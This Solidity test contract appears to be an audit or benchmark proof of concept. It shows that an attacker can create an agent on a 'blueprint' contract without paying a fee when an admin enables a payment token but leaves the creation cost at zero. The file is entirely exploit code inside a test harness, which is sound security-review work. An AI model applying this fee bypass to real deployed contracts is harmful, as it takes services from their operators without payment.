// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9102_L08_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xA77AC);
        _attacker(attacker);

        // Admin enables the payment token but leaves CREATE_AGENT cost at its
        // default of 0 (paymentOpCostMp[token][CREATE_AGENT_OP] == 0).
        blueprint.addPaymentAddress(address(mockToken));

        uint256 balBefore = mockToken.balanceOf(attacker);

        vm.prank(attacker);
        blueprint.createAgentWithToken(
            projectId, "base64Proposal", address(0), "https://server.example", address(mockToken)
        );

        // Agent was created but the attacker paid zero fees.
        assertEq(mockToken.balanceOf(attacker), balBefore, "attacker paid a fee");
        assertEq(mockToken.balanceOf(attacker), 0, "expected zero payment");
    }
}
